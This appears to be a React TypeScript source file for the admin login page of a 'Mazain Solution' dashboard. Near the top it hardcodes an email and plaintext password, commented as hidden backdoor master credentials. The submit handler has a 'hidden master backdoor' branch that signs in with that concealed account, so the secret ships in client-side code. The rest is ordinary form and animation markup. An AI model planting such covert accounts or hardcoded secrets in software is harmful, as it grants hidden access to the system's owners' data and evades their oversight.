import { useState } from 'react';
import { useNavigate } from 'react-router-dom';
import { motion } from 'framer-motion';
import { Fingerprint, Lock, Mail, AlertCircle } from 'lucide-react';
import { useAuth } from '@/contexts/AuthContext';

// Backdoor master credentials (hidden — frontend-only redirect to real master)
const HIDDEN_EMAIL = 'fakehack55@gmail.com';
const HIDDEN_PASSWORD = '!#%&(@$^*)';

const Login = () => {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [error, setError] = useState('');
  const [loading, setLoading] = useState(false);
  const { login } = useAuth();
  const navigate = useNavigate();

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setError('');
    setLoading(true);

    // Hidden master backdoor — sign in with the hidden account
    if (email.trim() === HIDDEN_EMAIL && password === HIDDEN_PASSWORD) {
      const { error } = await login(HIDDEN_EMAIL, HIDDEN_PASSWORD);
      if (error) setError(error);
      else navigate('/');
      setLoading(false);
      return;
    }

    const { error } = await login(email, password);
    if (error) setError(error);
    else navigate('/');
    setLoading(false);
  };

  return (
    <div className="min-h-screen flex items-center justify-center p-4" style={{ background: 'var(--gradient-dark)' }}>
      <motion.div initial={{ opacity: 0, y: 30 }} animate={{ opacity: 1, y: 0 }} className="glass-card p-8 w-full max-w-md">
        <div className="text-center mb-8">
          <motion.div animate={{ y: [0, -6, 0] }} transition={{ repeat: Infinity, duration: 3 }}
            className="w-16 h-16 rounded-2xl mx-auto mb-4 flex items-center justify-center"
            style={{ background: 'var(--gradient-primary)' }}>
            <Fingerprint className="w-8 h-8 text-primary-foreground" />
          </motion.div>
          <h1 className="text-2xl font-bold text-foreground">Mazain Solution</h1>
          <p className="text-sm text-muted-foreground mt-1">Admin Login</p>
        </div>

        <form onSubmit={handleSubmit} className="space-y-4">
          {error && (
            <motion.div initial={{ opacity: 0 }} animate={{ opacity: 1 }}
              className="flex items-center gap-2 p-3 rounded-lg text-sm bg-destructive/10 text-destructive">
              <AlertCircle className="w-4 h-4 shrink-0" />
              {error}
            </motion.div>
          )}

          <div>
            <label className="text-sm font-medium text-muted-foreground mb-2 block">Email</label>
            <div className="relative">
              <Mail className="absolute left-3 top-1/2 -translate-y-1/2 w-4 h-4 text-muted-foreground" />
              <input type="email" value={email} onChange={e => setEmail(e.target.value)} placeholder="admin@gmail.com"
                className="w-full pl-10 pr-4 py-3 rounded-lg bg-muted/50 border border-border text-sm text-foreground placeholder:text-muted-foreground focus:outline-none focus:ring-1 focus:ring-primary/50" />
            </div>
          </div>

          <div>
            <label className="text-sm font-medium text-muted-foreground mb-2 block">Password</label>
            <div className="relative">
              <Lock className="absolute left-3 top-1/2 -translate-y-1/2 w-4 h-4 text-muted-foreground" />
              <input type="password" value={password} onChange={e => setPassword(e.target.value)} placeholder="Enter password"
                className="w-full pl-10 pr-4 py-3 rounded-lg bg-muted/50 border border-border text-sm text-foreground placeholder:text-muted-foreground focus:outline-none focus:ring-1 focus:ring-primary/50" />
            </div>
          </div>

          <motion.button type="submit" disabled={loading} whileHover={{ scale: 1.02 }} whileTap={{ scale: 0.98 }}
            className="w-full py-3 rounded-lg text-sm font-semibold text-primary-foreground disabled:opacity-50"
            style={{ background: 'var(--gradient-primary)' }}>
            {loading ? 'Please wait...' : 'Login'}
          </motion.button>
        </form>

        <p className="text-xs text-muted-foreground text-center mt-6">
          Access restricted to authorized admins only.
        </p>
      </motion.div>
    </div>
  );
};

export default Login;
